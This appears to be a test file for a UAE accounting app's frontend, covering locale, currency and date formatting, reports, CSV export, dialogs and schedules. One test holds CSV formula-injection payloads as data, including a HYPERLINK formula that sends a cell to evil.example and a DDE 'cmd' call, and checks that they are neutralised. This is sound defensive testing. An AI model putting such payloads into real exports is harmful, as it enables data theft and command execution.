// What the app shows: language, figures, dates, themes, report labels, settings tabs and questions (i18n, format.ts,
// theme.svelte.ts, reports.ts, ledger.ts, settings.ts, dialog.svelte.ts, unsaved.ts, overcredit.ts, receivables.ts).
import { beforeEach, test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { guards, visits } from '../../scripts/test-app.mjs';
import { browser } from '../../scripts/test-browser.mjs';

const meta = { content: '', setAttribute(_: string, v: string) { this.content = v; } };
const root = { lang: '', dir: '', dataset: {} as Record<string, string>, style: { background: '' } };
const media = { matches: false, listeners: [] as (() => void)[], addEventListener(_: string, f: () => void) { this.listeners.push(f); }, removeEventListener() {} };
const onWindow: Record<string, () => void> = {};
const globals = () => ({
	document: { documentElement: root, querySelector: () => meta },
	matchMedia: () => media,
	addEventListener: (type: string, f: () => void) => void (onWindow[type] = f)
});
// The first visit, on a device in Russian.
browser({ ...globals(), navigator: { language: 'ru-RU' } });
const { applyLocale, bi, i18n, t, tc } = await import('./i18n/index.svelte.ts');
const first = i18n.locale;
const { ask, dialog } = await import('./dialog.svelte.ts');
const { ApiError } = await import('./api.ts');
const format = await import('./format.ts');
const { DIRHAM } = await import('./dirham.ts');
const { accountName, toCsv } = await import('./ledger.ts');
const { overCredit } = await import('./overcredit.ts');
const { changedMeanwhile, present } = await import('./changed.ts');
const receivables = await import('./receivables.ts');
const reports = await import('./reports.ts');
const { settingsTabs } = await import('./settings.ts');
const { app } = await import('./state.svelte.ts');
const { addMonths } = await import('./notices.ts');
const { uaeToday } = await import('./dates.ts');
const { dueRuns, firstDate, resumeIsRight, scheduleBill } = await import('./schedules.ts');
const { date } = format;
const { setTheme, startTheme, ui } = await import('./theme.svelte.ts');
const { askBeforeLeaving, guardUnsaved, hasUnsaved, noteEdit } = await import('./unsaved.ts');

beforeEach(() => {
	browser(globals());
	applyLocale('en');
});
const loaded = async (key: 'err.network', other: string) => {
	for (let i = 0; i < 200 && t(key) === other; i++) await new Promise((r) => setTimeout(r, 5));
};

test('The app starts in the device’s language; a chosen one is kept and sets the page’s direction', async () => {
	assert.equal(first, 'ru');
	const en = t('err.network');
	applyLocale('ar');
	assert.deepEqual([localStorage.getItem('locale'), root.lang, root.dir], ['ar', 'ar', 'rtl']);
	assert.notEqual(t('err.network'), en);
	applyLocale('zh');
	assert.deepEqual([root.lang, root.dir], ['zh', 'ltr']);
	for (const l of ['ru', 'zh', 'hi', 'es'] as const) {
		applyLocale(l);
		await loaded('err.network', en);
		assert.notEqual(t('err.network'), en, l);
	}
});

test('Texts take their values; an unknown code is shown as it is, never an empty label', () => {
	assert.equal(t('rb.agg_of.sum', { field: 'VAT' }), 'Sum of VAT');
	assert.equal(t('no.such.key' as never), 'no.such.key');
	assert.deepEqual([tc('emirate', 'DXB'), tc('emirate', 'Mars'), tc('emirate', null)], ['Dubai', 'Mars', '']);
	assert.deepEqual(bi('p.change'), { en: 'Change', ar: 'الباقي' });
	// A value that ends with a full stop ("31 дек. 2026 г.") brings the one of its sentence along.
	const ends = (date: string) => t('fw.period_open', { date }).slice(-10);
	assert.deepEqual([ends('31 Dec 2026'), ends('31 дек. 2026 г.')], [' Dec 2026.', 'к. 2026 г.']);
});

/** No-break spaces and isolates as plain text. */
const plain = (s: string) => s.replace(/[\u00a0\u202f]/g, ' ').replace(/[\u2066-\u2069\u200e\u200f\u061c]/g, '');

test('Amounts: the currency as printed in the UAE, Latin digits in Arabic, the Dirham sign when the company asks', () => {
	assert.equal(plain(format.money('1234.5')), 'AED 1,234.50');
	assert.equal(plain(format.money(null)), 'AED 0.00');
	assert.match(format.money('0.12345', 'USD', 4), /\$0\.1235$/);
	assert.equal(format.money('5', 'not a code'), 'not a code 5.00');
	assert.equal(format.num('1234.56789'), '1,234.5679');
	applyLocale('ar');
	assert.match(format.money('1234.5'), /1,234\.50/);
	format.useDirhamSign(true);
	assert.equal(plain(format.money('-5')), `-${DIRHAM} 5.00`);
	assert.ok(!format.money('5', 'USD').includes(DIRHAM));
	format.useDirhamSign(false);
});

test('Dates: a calendar date is the same day in every time zone, and what is no date is shown as it is', () => {
	const zone = process.env.TZ;
	try {
		for (const tz of ['Pacific/Kiritimati', 'Pacific/Pago_Pago', 'Asia/Dubai']) {
			process.env.TZ = tz;
			assert.equal(format.date('2026-12-01'), '1 Dec 2026', tz);
			assert.equal(format.monthLabel('2026-01'), 'Jan', tz);
			// A moment is on its UAE day: 00:30 in Dubai is still the day before in UTC. Access until the end of a day names it.
			assert.equal(format.date('2026-12-01T20:30:00Z'), '2 Dec 2026', tz);
			assert.equal(format.date(format.lastDay('2026-12-31T20:00:00Z')), '31 Dec 2026', tz);
		}
		assert.match(plain(format.dateTime('2026-12-01T20:30:00Z')), /^2 Dec 2026.* 12:30 am$/i);
		assert.match(plain(format.clock('2026-12-01T12:00:00Z')), /^4:00 pm$/i);
	} finally {
		if (zone === undefined) delete process.env.TZ;
		else process.env.TZ = zone;
	}
	assert.deepEqual([format.date(''), format.date('soon'), format.dateTime(null), format.dateTime('soon'), format.clock('soon')], ['', 'soon', '', 'soon', 'soon']);
	assert.match(format.hijri('2026-03-20'), /Shawwal.*1447|1447.*Shawwal/);
	applyLocale('ar');
	assert.match(format.hijri('2026-03-20'), /1447/);
	assert.deepEqual([format.hijri('soon'), format.hijri('2026-99-99'), format.hijri(undefined)], ['', '', '']);
	// In Arabic a date stands on its own: beside "INV-00036" its digits would join the number.
	for (const shown of [format.date('2026-12-17'), format.dateTime('2026-12-17T08:00:00Z')]) assert.match(shown, /^\u2068.*2026.*\u2069$/);
});

test('The theme follows the device until one is chosen, and paper is always light', () => {
	startTheme();
	assert.equal(root.dataset.theme, 'light');
	media.matches = true;
	media.listeners[0]();
	assert.deepEqual([ui.theme, root.dataset.theme, meta.content, root.style.background], ['dark', 'dark', '#050302', '#050302']);
	onWindow.beforeprint();
	assert.equal(root.dataset.theme, 'light');
	onWindow.afterprint();
	assert.equal(root.dataset.theme, 'dark');
	localStorage.setItem('theme', 'light');
	setTheme('light');
	assert.deepEqual([root.dataset.theme, localStorage.getItem('theme_choice'), localStorage.getItem('theme')], ['light', 'light', null]);
	media.listeners[0]();
	assert.equal(root.dataset.theme, 'light');
	setTheme('auto');
	assert.equal(root.dataset.theme, 'dark');
});

// --- Reports ------------------------------------------------------------------------------------------------------

const column = (field: string, kind: string, func: string | null = null) => ({ key: field, field, func, kind, label: '' }) as Parameters<typeof reports.cellText>[0];

test('A report’s cells read as words, dates and amounts', () => {
	const cells: [string, string, string | null, string][] = [
		['total', 'money', '1234.5', '1,234.50'], ['hours', 'number', '1.255', '1.26'], ['issue_date', 'date', '2026-12-01', '1 Dec 2026'], ['month', 'text', '2026-12', 'Dec 2026'],
		['status', 'text', 'overdue', 'Overdue'], ['category', 'text', 'S', 'Standard 5%'], ['category', 'text', 'travel', 'Travel'], ['category', 'text', 'import_goods', 'Imported goods (customs)'],
		['treatment', 'text', 'import_goods', 'Imported goods (customs)'], ['emirate', 'text', 'DXB', 'Dubai'], ['method', 'text', 'no_such', 'no_such'], ['customer', 'text', 'Acme', 'Acme'], ['total', 'money', null, ''], ['customer', 'text', '', '']
	];
	for (const [field, kind, value, shown] of cells) assert.equal(reports.cellText(column(field, kind), value), shown, `${field} ${value}`);
});

test('A report’s columns are named in the user’s language, the company’s own fields too', () => {
	reports.rememberCustom([{ key: 'size', label: 'Size', label_ar: 'الحجم' }]);
	reports.rememberDimensions([{ key: 'dim.b1', label: 'Branch' }, { key: 'status', label: 'not a dimension' }]);
	const labels = () => [column('customer', 'text'), column('month', 'text'), column('cf.size', 'text'), column('dim.b1', 'text'), column('total', 'money', 'sum'), column('total', 'money', 'avg'), column('', 'number', 'count')].map(reports.columnLabel);
	assert.deepEqual(labels(), ['Customer', 'Month', 'Size', 'Branch', 'Sum of Total', 'Average of Total', 'Count']);
	assert.equal(reports.fieldLabel('status'), 'Status');
	assert.equal(reports.fieldLabel('dim.unknown'), t('dim.filter'));
	applyLocale('ar');
	assert.equal(labels()[2], 'الحجم');
	assert.equal(labels()[0], 'العميل');
});

test('A new report starts with readable columns; a grouped one is sorted by its group and totals', () => {
	const fields = ['id', 'number', 'date', 'customer', 'net', 'vat', 'total'].map((key) => ({ key, label: key, kind: key === 'id' ? 'id' : 'text', group: false, values: [] }) as const);
	const def = reports.starter({ key: 'invoices', label: '', admin: false, allowed: true, date: true, fields: [...fields] });
	assert.deepEqual([def.source, def.columns], ['invoices', ['number', 'date', 'customer', 'net', 'vat']]);
	assert.deepEqual(reports.outputKeys(def), def.columns);
	assert.deepEqual(reports.outputKeys({ ...def, group_by: 'month', aggregates: [{ func: 'sum', field: 'net' }, { func: 'count' }] }), ['month', 'sum_net', 'count']);
	assert.notEqual(reports.emptyFilters().status, reports.emptyFilters().status, 'reports do not share their filters');
});

test('When a management pack is sent, in words', () => {
	const s = { weekday: 1, day: 5, month: 3 };
	assert.deepEqual((['week', 'month', 'quarter', 'year'] as const).map((every) => reports.scheduleText({ every, ...s })), ['Every Monday', 'Monthly on day 5', 'Quarterly on day 5', 'Yearly on 5 March']);
	assert.equal(reports.scheduleText({ every: 'year', weekday: 1, day: 1 }), 'Yearly on 1 January');
	assert.deepEqual([reports.weekdayName(7), reports.monthName(12)], ['Sunday', 'December']);
});

test('The ledger names its own accounts in the user’s language, and its CSV opens in a spreadsheet', async () => {
	assert.equal(accountName({ code: '2310', name: 'Pension contributions payable', role: '2310' }), 'Pension contributions payable');
	assert.equal(accountName({ code: '7999', name: 'Our own account' }), 'Our own account');
	const csv = toCsv([['Name', 'Net'], ['Acme, "LLC"', 5], ['line\nbreak', null]]);
	const bytes = Buffer.from(await csv.arrayBuffer());
	assert.deepEqual([...bytes.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
	assert.equal(bytes.subarray(3).toString(), 'Name,Net\r\n"Acme, ""LLC""",5\r\n"line\nbreak",');
});

test('A name in a CSV made in the browser never runs as a formula, and numbers stay numbers', async () => {
	const texts = ['=HYPERLINK("https://evil.example/?x="&A2,"Total")', "=cmd|' /C calc'!A0", '+1+1', '-1+1', '@SUM(A1)', '\t=1', '-0x10', '- 5'];
	const numbers = ['-5.00', '+5', '-1234567.89', '-1e3', '-.5', -5, 0, '1,000.00', '2026-12-28'];
	const lines = async (cells: (string | number)[]) => (await toCsv(cells.map((c) => [c])).text()).replace(/^\ufeff/, '').split('\r\n');
	const cells = await lines(texts);
	assert.ok(cells.every((c) => /^"?'/.test(c)), JSON.stringify(cells));
	assert.equal(cells[0], `"'=HYPERLINK(""https://evil.example/?x=""&A2,""Total"")"`);
	assert.match(await toCsv([['\r=1']]).text(), /"'\r=1"/);
	assert.deepEqual(await lines(numbers), ['-5.00', '+5', '-1234567.89', '-1e3', '-.5', '-5', '0', '"1,000.00"', '2026-12-28']);
});

// --- Settings and questions ---------------------------------------------------------------------------------------

test('Settings show each member the tabs they may use', () => {
	const tabs = (role: string, access?: object) => ((app.company = { role, access } as never), settingsTabs().map((x) => x.id));
	assert.equal(tabs('owner').length, 15);
	assert.deepEqual(tabs('employee'), ['security', 'preferences']);
	assert.deepEqual(tabs('admin', { settings: 'none' }), ['security', 'preferences']);
	const accountant = tabs('accountant', { tax: 'none' });
	for (const hidden of ['email', 'packs', 'tax', 'data'] as const) assert.equal(accountant.includes(hidden), hidden === 'data', hidden);
	const restricted = tabs('admin', { payroll: 'none' });
	assert.deepEqual([restricted.includes('packs'), restricted.includes('email')], [false, true], 'a pack covers every area');
	applyLocale('ar');
	const company = settingsTabs()[0];
	assert.notEqual(company.label, company.en);
	app.company = null;
});

test('A new question closes the one before as declined', async () => {
	const one = ask({ title: 'Delete?' });
	const two = ask({ title: 'Password?', password: true });
	assert.equal(await one, false);
	assert.equal(dialog.current!.title, 'Password?');
	dialog.current!.resolve('secret');
	assert.equal(await two, 'secret');
});

test('A page with unsaved work asks before it is left, then goes on the way they were leaving', async () => {
	let dirty = false;
	guardUnsaved((how) => dirty && how !== 'goto'); // a modal: code that saved and moves on is not asked
	askBeforeLeaving();
	assert.equal(hasUnsaved(), false);
	guards.at(-1)({ type: 'link', to: { url: new URL('https://app.test/c/1/bank') }, cancel: () => assert.fail('nothing to lose') });
	dirty = true;
	assert.equal(hasUnsaved(), true);
	guards.at(-1)({ type: 'goto', to: { url: new URL('https://app.test/c/1/bank') }, cancel: () => assert.fail('saved') });
	guardUnsaved(() => true); // a second form on the page: still one question
	const back: number[] = [];
	const leave = async (agree: boolean, nav: object) => {
		let held = false;
		const leaving = { to: { url: new URL('https://app.test/c/1/bank') }, cancel: () => void (held = true), ...nav };
		const answered = guards.at(-1)(leaving);
		assert.equal(dialog.current!.title, t('common.discard_title'));
		dialog.current!.resolve(agree);
		await answered;
		assert.equal(held, true);
		if (agree) await guards.at(-1)({ ...leaving, cancel: () => assert.fail('asked already') });
	};
	browser({ ...globals(), history: { go: (n: number) => back.push(n) } });
	visits.length = 0;
	await leave(false, { type: 'link' });
	assert.deepEqual(visits, []);
	await leave(true, { type: 'link' });
	assert.equal(String(visits[0][0]), 'https://app.test/c/1/bank');
	await leave(true, { type: 'popstate', delta: -1 });
	assert.deepEqual(back, [-1]);
	await leave(true, { type: 'link', willUnload: true, to: { url: new URL('https://pay.example/') } });
	assert.equal(location.href, 'https://pay.example/');
	assert.equal(visits.length, 1);
	let reload = false;
	dialog.current = null;
	await guards.at(-1)({ type: 'leave', to: null, cancel: () => (reload = true) });
	assert.ok(reload && !dialog.current, 'reloading: the browser asks');
});

test('Past a credit limit an owner gives a reason and it goes on; others, and other errors, do not', async () => {
	const words = { title: 'Over the limit', reason: 'Reason', confirm: 'Issue' };
	const sent: (string | undefined)[] = [];
	const send = async (reason?: string) => {
		sent.push(reason);
		if (!reason) throw new ApiError(409, 'credit_hold', 'Acme owes AED 5,000');
		return 'issued';
	};
	const answer = (v: string | boolean) => setImmediate(() => dialog.current!.resolve(v));
	answer('paid by cheque today');
	assert.equal(await overCredit(send, true, words), 'issued');
	assert.deepEqual([sent, dialog.current!.body], [[undefined, 'paid by cheque today'], 'Acme owes AED 5,000']);
	answer(false);
	assert.equal(await overCredit(send, true, words), null);
	applyLocale('ar');
	answer(false);
	await overCredit(send, true, words);
	assert.equal(dialog.current!.body, t('err.credit_hold'));
	await assert.rejects(overCredit(send, false, words), { error: 'credit_hold' });
	await assert.rejects(overCredit(async () => { throw new ApiError(422, 'validation', ''); }, true, words), { error: 'validation' });
});

test('A record someone else saved meanwhile is loaded on a click; what was typed stays until then', async () => {
	let loads = 0;
	const load = () => void loads++;
	const stale = new ApiError(409, 'record_changed', 'Someone else changed this');
	const answer = (v: boolean) => setImmediate(() => dialog.current!.resolve(v));
	answer(false);
	assert.deepEqual([await changedMeanwhile(stale, load), loads], [true, 0]);
	assert.deepEqual([dialog.current!.body, dialog.current!.confirm], [t('err.record_changed'), t('changed.load')]);
	answer(true);
	assert.deepEqual([await changedMeanwhile(new ApiError(409, 'customer_changed', ''), load), loads], [true, 1]);
	// Any other refusal is the form's to show.
	assert.equal(await changedMeanwhile(new ApiError(409, 'duplicate', ''), load), false);
	assert.equal(await changedMeanwhile(new ApiError(422, 'validation', ''), load), false);
	assert.equal(present([{ id: 'a' }, { id: 'b' }], 'b').id, 'b');
	assert.throws(() => present([{ id: 'a' }], 'b'), { error: 'not_found' });
});

test('A document goes by WhatsApp in the tab opened on the click, else by the share sheet, else to the clipboard', async () => {
	const opened: unknown[] = [];
	let copied = '';
	const nav = (share?: () => Promise<void>) => ({ share, clipboard: { writeText: async (s: string) => void (copied = s) } });
	const popup = (allowed: boolean) => ({ open: (...a: unknown[]) => (opened.push(a[0]), allowed ? { location: {} } : null) });
	const tab = () => ({ opener: 'us' as unknown, location: { href: '' }, closed: false, close() { this.closed = true; } });
	browser({ ...globals(), window: popup(true), navigator: nav() });
	assert.ok(receivables.blankTab());
	const one = tab();
	assert.equal(await receivables.openWhatsapp(one as never, '+971501234567', 'Hi & bye'), 'opened');
	assert.equal(one.opener, null);
	const url = new URL(one.location.href);
	assert.ok(url.href.includes('971501234567') && url.searchParams.get('text') === 'Hi & bye');
	assert.equal(await receivables.openWhatsapp(null, '+971501234567', 'Hi'), 'opened');
	assert.deepEqual([opened[0], String(opened[1]).startsWith('https://')], ['about:blank', true]);
	const two = tab();
	browser({ ...globals(), window: popup(false), navigator: nav(async () => {}) });
	assert.equal(await receivables.openWhatsapp(two as never, null, 'Hi'), 'shared');
	assert.equal(two.closed, true);
	browser({ ...globals(), window: popup(false), navigator: nav(async () => { throw new Error('cancelled'); }) });
	assert.equal(await receivables.openWhatsapp(null, '+971501234567', 'Copy me'), 'copied');
	assert.equal(copied, 'Copy me');
});

test('Every field that keeps an invoice from being issued is named in words', async () => {
	const { problemLabel, problemsText } = await import('./problems.ts');
	const { ApiError } = await import('./api.ts');
	// The fields the pre-issue check names, and those of the issue itself.
	const source = readFileSync(new URL('../../../backend/src/pint_ae.rs', import.meta.url), 'utf8').split('#[cfg(test)]')[0];
	const checked = [...source.matchAll(/e\.add\((?:format!\()?"([^"]+)"/g)].map((m) => m[1].replace('{i}', '0'));
	assert.ok(checked.includes('customer.trn') && checked.includes('lines.0.hs_code'), `the scan broke: ${checked}`);
	const issue = ['customer_id', 'issue_date', 'supply_date', 'due_date', 'exchange_rate', 'emirate', 'lines.0.unit_price', 'lines.0.quantity', 'credit_note.original_invoice_id', 'debit_note.original_invoice_id'];
	for (const locale of ['en', 'ar'] as const) {
		applyLocale(locale);
		for (const field of [...checked, ...issue]) assert.doesNotMatch(problemLabel(field), /_|\.\w/, `${locale}: ${field}`);
	}
	applyLocale('en');
	assert.equal(problemLabel('customer_id'), 'Customer');
	assert.equal(problemLabel('customer.trn'), 'Customer · TRN (VAT)');
	assert.equal(problemsText(new ApiError(422, 'validation_failed', 'Some fields are invalid', { 'customer.trn': 'required' })), 'Customer · TRN (VAT): Required');
	assert.equal(problemsText(new ApiError(409, 'x', 'Say why')), 'Say why');
	assert.equal(problemLabel('lines.1.hs_code'), 'Item 2 · HS code');
});

test('A record the server questions as repeated is sent again only once the user confirms it', async () => {
	const { askDuplicate } = await import('./duplicate.ts');
	const sent: (true | undefined)[] = [];
	const server = async (confirmed?: true) => {
		sent.push(confirmed);
		if (!confirmed) throw new ApiError(409, 'duplicate', 'Already recorded');
		return 'saved';
	};
	const answer = async (yes: boolean) => {
		dialog.current = null;
		const result = askDuplicate(server, 'Another payment?');
		while (!dialog.current) await new Promise((r) => setTimeout(r));
		assert.equal(dialog.current.body, 'Another payment?');
		dialog.current.resolve(yes);
		return result;
	};
	assert.equal(await answer(false), null);
	assert.deepEqual(sent.splice(0), [undefined]);
	assert.equal(await answer(true), 'saved');
	assert.deepEqual(sent, [undefined, true]);
	await assert.rejects(askDuplicate(async () => Promise.reject(new ApiError(422, 'validation_failed', 'No')), ''), { status: 422 });
});

test('A schedule’s past dates are counted as the server makes them', () => {
	const s = (start_date: string, frequency = 'monthly', more = {}) => ({ start_date, frequency, interval: 1, ...more });
	const today = '2026-12-28';
	const rent = dueRuns(s('2026-01-01'), today);
	assert.deepEqual([rent.due.length, rent.due[0], rent.due[11], rent.next], [12, '2026-01-01', '2026-12-01', '2027-01-01']);
	assert.deepEqual(dueRuns(s('2026-01-31'), '2026-04-30'), { due: ['2026-01-31', '2026-02-28', '2026-03-31', '2026-04-30'], next: '2026-05-31' });
	assert.deepEqual(dueRuns(s('2026-11-15', 'quarterly', { interval: 2 }), today), { due: ['2026-11-15'], next: '2027-05-15' });
	assert.deepEqual(dueRuns(s('2024-02-29', 'yearly'), today), { due: ['2024-02-29', '2025-02-28', '2026-02-28'], next: '2027-02-28' });
	assert.deepEqual(dueRuns(s('2026-12-14', 'weekly'), today), { due: ['2026-12-14', '2026-12-21', '2026-12-28'], next: '2027-01-04' });
	assert.deepEqual(dueRuns(s('2026-10-15', 'monthly', { end_date: '2026-11-15' }), today), { due: ['2026-10-15', '2026-11-15'], next: null });
	assert.equal(dueRuns(s('2026-01-01', 'monthly', { max_runs: 5 }), today).due.length, 5);
	// Changed after runs up to 1 October: only what is left.
	assert.deepEqual(dueRuns(s('2026-01-01', 'monthly', { max_runs: 11 }), today, '2026-10-01', 10), { due: ['2026-11-01'], next: '2027-01-01' });
	assert.deepEqual(dueRuns(s('2027-01-01'), today), { due: [], next: '2027-01-01' });
	assert.deepEqual(dueRuns(s(''), today), { due: [], next: null });
});

test('Saving a schedule with past dates asks once: make them, start with the next date, or neither', async () => {
	const today = uaeToday();
	const first = `${addMonths(today, -14).slice(0, 7)}-01`; // more than a year ago: still one question
	const s = { start_date: first, frequency: 'monthly', interval: 1 };
	const { due, next } = dueRuns(s, today);
	assert.equal(due.length, 15);
	assert.equal(next, `${addMonths(today, 1).slice(0, 7)}-01`);
	for (const [answer, saved] of [[true, next], ['other', first], [false, null]] as const) {
		const start = firstDate(s, 'send');
		const asked = dialog.current!;
		assert.equal(asked.title, 'Make 15 invoices for past dates?');
		assert.match(asked.body!, /issued with their numbers and emailed to the customer/);
		assert.ok(asked.body!.includes(date(first)) && asked.body!.includes(date(due[14])));
		assert.deepEqual([asked.confirm, asked.other], [`Start with ${date(next)}`, 'Make all 15']);
		dialog.current = null;
		asked.resolve(answer);
		assert.equal(await start, saved);
		assert.equal(dialog.current, null, 'no second question');
	}
	// Nothing comes after the end: make them or not.
	const ended = firstDate({ ...s, end_date: today }, 'booked');
	assert.deepEqual([dialog.current!.confirm, dialog.current!.other], ['Make all 15', undefined]);
	dialog.current!.resolve(true);
	assert.equal(await ended, first);
	const long = firstDate({ start_date: addMonths(today, -12), frequency: 'weekly', interval: 1 }, 'draft');
	assert.match(dialog.current!.body!, /makes 36 at a time/);
	dialog.current!.resolve(false);
	assert.equal(await long, null);

	dialog.current = null;
	assert.equal(await firstDate({ ...s, start_date: today }, 'issue'), today, 'one document, of today');
	assert.equal(await firstDate(s, 'issue', { start_date: first, paused: false, runs: 15, history: [{ run_date: due[14]! }] }), first, 'all made already');
	assert.equal(await firstDate(s, 'issue', { start_date: first, paused: true, runs: 0 }), first, 'paused: asked when it is resumed');
	assert.equal(dialog.current, null);
	const resumed = resumeIsRight({ ...s, next_run: due[12]!, runs: 12 }, 'posted');
	assert.equal(dialog.current!.title, 'Make 3 journal entries for past dates?');
	dialog.current!.resolve(false);
	assert.equal(await resumed, false);
	assert.equal(await resumeIsRight({ ...s, next_run: next, runs: 15 }, 'posted'), true);
	dialog.current = null;
});

test('A schedule’s form sends back what it does not show of the bill', () => {
	// Office rent of 1,000 + 50 with 40% of the VAT recoverable, made by a tool: renamed, each bill still recovers 20.
	const was = {
		supplier_name: 'Landlord', supplier_trn: '100123456700003', supplier_country: 'AE', description: 'Office', category: 'rent',
		currency: 'USD', exchange_rate: '3.6725', net_amount: '1000', vat_amount: '50', treatment: 'standard', recoverable_percent: '40',
		attribution: 'residual', project_id: 'p1', dims: { d1: 'v1' }, account: '6110', lease_id: 'l1', supplier_office: { label: 'Dubai' }
	} as const;
	const typed = { supplier_name: 'Landlord', supplier_trn: '100123456700003', description: 'Office', category: 'rent', currency: 'USD', net_amount: '1000', vat_amount: '50', treatment: 'standard' } as const;
	assert.deepEqual(scheduleBill(was, { ...typed, description: 'Office, floor 2' }), { ...was, description: 'Office, floor 2' });
	// What belonged to a value that is another now goes with it; a blocked category recovers what the server says.
	const food = scheduleBill(was, { ...typed, category: 'entertainment' });
	assert.deepEqual([food.recoverable_percent, food.account, food.lease_id, food.attribution, food.project_id], [undefined, undefined, undefined, 'residual', 'p1']);
	const other = scheduleBill(was, { ...typed, supplier_name: 'New landlord', supplier_trn: undefined, currency: 'AED', category: 'office' });
	assert.deepEqual([other.supplier_office, other.exchange_rate, other.supplier_trn, other.recoverable_percent], [undefined, undefined, undefined, '40']);
	// The lines of a bill the form cannot show stay.
	const lines = [{ description: 'Desk', net_amount: '600' }, { description: 'Chair', net_amount: '400' }] as never[];
	assert.deepEqual(scheduleBill({ ...was, lines }, typed).lines, lines);
	assert.deepEqual(scheduleBill(null, typed), typed);
});
